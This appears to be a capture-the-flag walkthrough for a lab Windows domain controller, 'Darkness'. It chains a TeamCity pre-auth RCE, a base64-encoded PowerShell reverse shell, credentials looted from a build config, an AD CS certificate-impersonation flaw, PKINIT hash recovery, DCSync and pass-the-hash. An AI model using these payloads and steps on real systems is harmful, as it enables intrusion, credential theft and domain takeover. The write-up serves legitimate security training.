# Darkness

> **Placeholders** — substitute throughout:
> - `<target_ip>` — box IP (the domain controller, `DC01`)
> - `<attacker_ip>` — your `tun0` address
> - `<dc01_nt_hash>` — the `DC01$` machine-account NT hash recovered at the PKINIT step
> - `<administrator_nt_hash>` — the built-in Administrator NT hash recovered via DCSync
>
> Domain: `darkness.htb`. Instance hashes and flags regenerate on every spawn.

---

## 0. Attacker-Box Prerequisites

```bash
# core tooling (skip any already installed)
sudo apt install -y nmap ldap-utils netexec evil-winrm certipy-ad impacket-scripts faketime

mkdir -p ~/Darkness && cd ~/Darkness
```

The one non-obvious dependency is a **current Impacket built from source** — the Certighost
step (§9) fails against an older build. That install and its two sanity checks live in §9,
next to the exploit that needs them.

---

## 1. Find Open Ports and Services

Command:

```bash
nmap -sC -sV <target_ip> -oA nmap_output
```

The scan identifies the target as **Windows** and reveals a full Active Directory
service spread on a domain controller:

```text
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
80/tcp   open  http          Microsoft IIS httpd 10.0
|_http-title: Did not follow redirect to http://darkness.htb/
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: DARKNESS.HTB)
445/tcp  open  microsoft-ds
464/tcp  open  kpasswd5
593/tcp  open  ncacn_http
636/tcp  open  ssl/ldap
3268/tcp open  ldap
3269/tcp open  ssl/ldap
Service Info: Host: DC01; OS: Windows
```

Observations:

- `53` DNS, `88` Kerberos, `389/636/3268/3269` LDAP, `445` SMB — a full AD stack; the host is **DC01** in **DARKNESS.HTB**.
- `80/tcp` is **IIS 10.0** redirecting to `http://darkness.htb/`.
- The SSL certificate SANs confirm `DC01.DARKNESS.HTB`, `DARKNESS.HTB`, `DARKNESS`.

Add the names to `/etc/hosts`:

```bash
echo "<target_ip>  darkness.htb DC01.darkness.htb DC01" | sudo tee -a /etc/hosts
```

---

## 2. Investigate the Web Service

Open `http://darkness.htb/` in a browser. It is a single static marketing page —
"Darkness Security", a Bootstrap one-pager with a `sales@darkness.htb` contact and no
login, no upload, no forms.

```bash
whatweb http://darkness.htb/
curl -s http://darkness.htb/ | sed 's/<[^>]*>//g' | grep -viE '^\s*$'
```

Reading the body copy turns up a human name in a testimonial — **Lauren Dustiness,
Founder & CEO.** Directory and vhost brute-forcing come back empty:

```bash
ffuf -k -u http://darkness.htb/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -e .aspx,.asp,.html -ac
ffuf -u http://darkness.htb/ -H "Host: FUZZ.darkness.htb" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt -ac
```

Only `index.html` exists, and every unknown vhost collapses to an identical `302`. The
site is a **decoy** — the real content is not reachable by guessing. It has to be read
out of Active Directory itself.

---

## 3. Enumerate AD DNS over Anonymous LDAP

Anonymous LDAP against the main naming context is locked down (it returns only
referrals), but the **AD-integrated DNS partition** (`DomainDnsZones`) allows an
anonymous read of its `dnsNode` objects:

```bash
ldapsearch -x -H ldap://<target_ip> -b "DC=DomainDnsZones,DC=darkness,DC=htb" "(objectClass=dnsNode)" dc name
```

Among the standard SRV / `_msdcs` records, a non-default host record appears:

```text
dc: dc01
dc: devops-portal
```

**`devops-portal`** is the hidden vhost the decoy site was hiding. Add it and probe it:

```bash
echo "<target_ip>  devops-portal.darkness.htb" | sudo tee -a /etc/hosts
whatweb http://devops-portal.darkness.htb/
```

```text
HTTP/1.1 401
WWW-Authenticate: Basic realm="TeamCity"
TeamCity-Node-Id: MAIN_SERVER
X-Powered-By: ARR/3.0
```

It is a **JetBrains TeamCity** server, reverse-proxied by IIS Application Request
Routing (ARR).

---

## 4. Foothold — TeamCity RCE (CVE-2026-63077)

Read the version from the login page:

```bash
curl -s http://devops-portal.darkness.htb/login.html | grep -ioE 'Version [0-9.]+ \(build [0-9]+\)'
```

```text
Version 2026.1.2 (build 222647)
```

TeamCity **2026.1.2** is vulnerable to **CVE-2026-63077** — a critical, pre-auth remote
code execution flaw in the agent-polling protocol (XStream deserialization), fixed in
2026.1.3 / 2025.11.7. The agent endpoint is plain HTTP and proxies through ARR on port
80, so the reverse proxy is the delivery path.

Using the public proof-of-concept for CVE-2026-63077
([sfewer-r7/CVE-2026-63077](https://github.com/sfewer-r7/CVE-2026-63077/blob/main/CVE-2026-63077.py)),
the shell is delivered through the PoC's `--cmd` option with a reverse-shell payload,
caught on a local listener. Fill in the three commands you used:

```bash
# 1) Start a listener on the attacking host (your chosen port)
nc -lvnp 8888

# 2) Reverse-shell payload to pass via --cmd
LHOST=$(ip -4 addr show tun0 | grep -oP '(?<=inet\s)\d+(\.\d+){3}')
PS='$c=New-Object System.Net.Sockets.TCPClient("'"$LHOST"'",8888);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+"PS "+(pwd).Path+"> ";$sb=([text.encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()'
B64=$(echo -n "$PS" | iconv -t UTF-16LE | base64 -w0)
echo "powershell -nop -w hidden -enc $B64"

# 3) Run the PoC against the TeamCity endpoint, passing the payload to --cmd
python3 exploit.py --cmd "powershell -nop -w hidden -enc $B64" http://devops-portal.darkness.htb/
```

The callback lands a shell as the TeamCity service account:

```text
whoami
darkness\svc_teamcity
```

> The exploit runs in the context of the TeamCity server process — here, the domain
> service account `DARKNESS\svc_teamcity`. Note your attacking IP (LHOST / `tun0`) for
> the payload in step 2.

---

## 5. Loot Domain Credentials from the TeamCity Config

As `svc_teamcity`, mine the TeamCity project configuration on disk. The build
configurations under the *PlatformEngineering* project store a deploy credential as a
plaintext environment variable:

```powershell
Select-String -Path C:\ProgramData\JetBrains\TeamCity\config\projects\PlatformEngineering\buildTypes\*.xml -Pattern 'DEPLOY_CREDS|DARKNESS\\'
```

```text
<param name="env.DEPLOY_CREDS" value="DARKNESS\l.dustiness:k7m3np9qx2vw" spec="text" />
```

Domain credentials: **`l.dustiness : k7m3np9qx2vw`**. The build-config chat logs also
disclose the wider employee roster (`m.ashford`, `k.sato`, `c.fortuna`, `a.fontaine`)
and confirm the `f.lastname` naming scheme.

---

## 6. Log In over WinRM as l.dustiness

Validate the credential and confirm WinRM access:

```bash
nxc smb   <target_ip> -u l.dustiness -p 'k7m3np9qx2vw'
nxc winrm <target_ip> -u l.dustiness -p 'k7m3np9qx2vw'
```

```text
WINRM  ... [+] DARKNESS.HTB\l.dustiness:k7m3np9qx2vw (Pwn3d!)
```

`l.dustiness` is a member of **Remote Management Users**, so drop into an interactive
shell:

```bash
evil-winrm -i <target_ip> -u l.dustiness -p 'k7m3np9qx2vw'
```

---

## 7. User Flag

```cmd
type C:\Users\l.dustiness\Desktop\user.txt
```

The user flag is obtained.

---
## 8. Enumerate Active Directory Certificate Services

With domain credentials in hand, enumerate the PKI. The box runs an Enterprise CA, so check
for the classic ESC misconfigurations first:

```bash
certipy-ad find -u l.dustiness@darkness.htb -p 'k7m3np9qx2vw' -dc-ip <target_ip> -stdout -vulnerable
```

```text
Certificate Authorities
    CA Name : DARKNESS-CA
    ...
[!] No vulnerable certificate templates found
```

Observations:

- An Enterprise CA, **`DARKNESS-CA`**, is present, but the templates are hardened — web
  enrollment is off, *User Specified SAN* is disabled, and `ManageCA` is admins-only. None of
  the classic ESC1–ESC8 paths apply.
- A clean ESC result is the tell that the escalation is the newer CA-side flaw, not a
  template misconfiguration.

---

## 9. Root via CVE-2026-54121 (Certighost)

**CVE-2026-54121** is an improper-authorization flaw in the AD CS certificate-request flow
that lets a low-privileged domain user obtain a certificate *as the domain controller's own
machine account* (`DC01$`) — i.e. DC impersonation. At a high level the exploit:

1. Creates a rogue computer account (possible because `MachineAccountQuota > 0`).
2. Stands up rogue LSA/SMB and LDAP servers on the attacking host.
3. Drives the CA into authenticating the request through those rogue services so the policy
   module approves and **issues a certificate for `DC01$`**.

**Prerequisites — tooling.** Certighost needs a current Impacket build; an older one fails the
CA callback (see the note after the run). Work inside a virtualenv and install Impacket from
source:

```bash
python3 -m venv venv --system-site-packages
source venv/bin/activate
git clone https://github.com/fortra/impacket.git ~/impacket
pip install ~/impacket --no-build-isolation
```

Confirm the build ships the two pieces this chain relies on — both must print `True`:

```bash
python3 -c "from impacket import smbserver; print(hasattr(smbserver, 'NetLogon'))"
python3 -c "from impacket.ldap.ldap import LDAPConnection; print(hasattr(LDAPConnection, 'add'))"
```

Using the public Certighost proof-of-concept for CVE-2026-54121
([aniqfakhrul/CVE-2026-54121](https://github.com/aniqfakhrul/CVE-2026-54121)). Invoke it with the venv's interpreter
explicitly, since `sudo` otherwise ignores the activated venv:

```bash
sudo ./venv/bin/python certighost.py \
  -d darkness.htb -u l.dustiness -p 'k7m3np9qx2vw' \
  --dc-ip <target_ip> --ca DARKNESS-CA --ca-ip <target_ip> \
  --listener <attacker_ip> --target-san 'DC01$' --template Machine
```

```text
[DEBUG] CA RPC: request_id=XX, disposition=3 (CR_DISP_ISSUED)
    Saved: dc01.pfx
```

> The rogue SMB server must complete the Netlogon secure-channel validation for the CA's
> callback to succeed, which requires an Impacket build that ships `smbserver.NetLogon`. An
> older Impacket silently fails the callback and the CA returns `0x800706ba` ("Denied by
> Policy Module") — this looks like a target-side policy block but is actually a missing
> capability on the attacker's toolchain.

The result is `dc01.pfx`, a certificate for the domain controller's account.

---

## 10. Authenticate as DC01$ and Recover Its Hash (PKINIT)

PKINIT with the issued certificate yields a TGT for `DC01$`, and certipy then UnPACs the NT
hash out of it. This step is Kerberos, so the clock must be within five minutes of the DC —
and this box's DC runs roughly eight hours ahead of real time:

```bash
# Fake the clock for the certipy process only. A hypervisor guest time-sync
# (VMware Tools / VirtualBox Guest Additions) keeps reverting a manually stepped
# clock, so scope the offset to this one process instead of fighting it system-wide.
OFF=$(sudo ntpdate -q <target_ip> 2>/dev/null | awk 'NR==1{printf "%d",$4}')
FAKED=$(date -d "+${OFF} seconds" '+%Y-%m-%d %H:%M:%S')
faketime "$FAKED" certipy-ad auth -pfx dc01.pfx -dc-ip <target_ip>
```

```text
[*] Got hash for 'dc01$@darkness.htb': aad3b435b51404eeaad3b435b51404ee:<dc01_nt_hash>
```

> If `certipy auth` dies with `KRB_AP_ERR_SKEW (Clock skew too great)` even after `ntpdate`
> steps the clock, a hypervisor is resyncing the guest clock back to host time. `faketime`
> sidesteps it by faking the clock only inside the certipy process.

---

## 11. DCSync the Administrator Hash

`DC01$` is the domain controller's machine account, so it holds directory-replication rights.
Use them to DCSync the built-in Administrator (DRSUAPI, NTLM — no Kerberos, so no clock
concern):

```bash
impacket-secretsdump 'darkness.htb/DC01$@<target_ip>' -hashes :<dc01_nt_hash> -just-dc-user Administrator
```

```text
Administrator:500:aad3b435b51404eeaad3b435b51404ee:<administrator_nt_hash>:::
```

---

## 12. Pass-the-Hash and Root Flag

```bash
evil-winrm -i <target_ip> -u Administrator -H <administrator_nt_hash>
```

```cmd
type C:\Users\Administrator\Desktop\root.txt
```

The root flag is obtained.

---

## Gotchas (why a blind run stalls)

- **TeamCity foothold** runs as the `svc_teamcity` service account, not SYSTEM — the deploy
  credential in the project config is the pivot, not a local privesc.
- **Certighost `0x800706ba` ("Denied by Policy Module")** is misleading: it is almost always a
  *stale Impacket on the attacker host*, not a CA policy block. Build Impacket from source and
  run the two `hasattr` checks in §9 before blaming the target. LDAPS computer creation also
  throws `WILL_NOT_PERFORM`; the PoC's SAMR fallback handles it, so that error is expected.
- **Clock skew** — this DC runs ~8h ahead, and a hypervisor guest time-sync (VMware Tools /
  VirtualBox Guest Additions) drags a stepped clock back within seconds. `ntpdate -q` only
  *queries* the offset; drop `-q` to actually step. For the Kerberos/PKINIT step, wrap just that
  one process in `faketime` (§10) so the hypervisor can't undo it mid-auth.
- **Kerberos vs NTLM** — PKINIT (§10) needs the clock synced; DCSync and pass-the-hash (§11–12)
  are NTLM over DRSUAPI/WinRM and ignore the clock, so no `faketime` is needed there.

---

## Cleanup

- Delete the rogue computer account Certighost created (its name starts `GHOST…`) once done,
  e.g. with `bloodyAD` or an LDAP delete as `l.dustiness`.
- Remove local artifacts: `dc01.pfx`, `dc01.ccache`, and any `administrator` cert output.
- Restore time sync: `sudo timedatectl set-ntp true` (and re-enable the hypervisor time-sync if
  you disabled it for the PKINIT step).

---

# Attack Chain

```text
Anonymous DNS-over-LDAP (DomainDnsZones) → hidden vhost devops-portal (TeamCity) →
TeamCity RCE CVE-2026-63077 → shell as svc_teamcity →
DEPLOY_CREDS from project config (l.dustiness) → WinRM → User Flag →
AD CS enum (classic ESCs hardened) → CVE-2026-54121 "Certighost" → certificate as DC01$ →
PKINIT (faketime for clock skew) → DC01$ hash → DCSync Administrator →
Pass-the-Hash over WinRM → Root Flag
```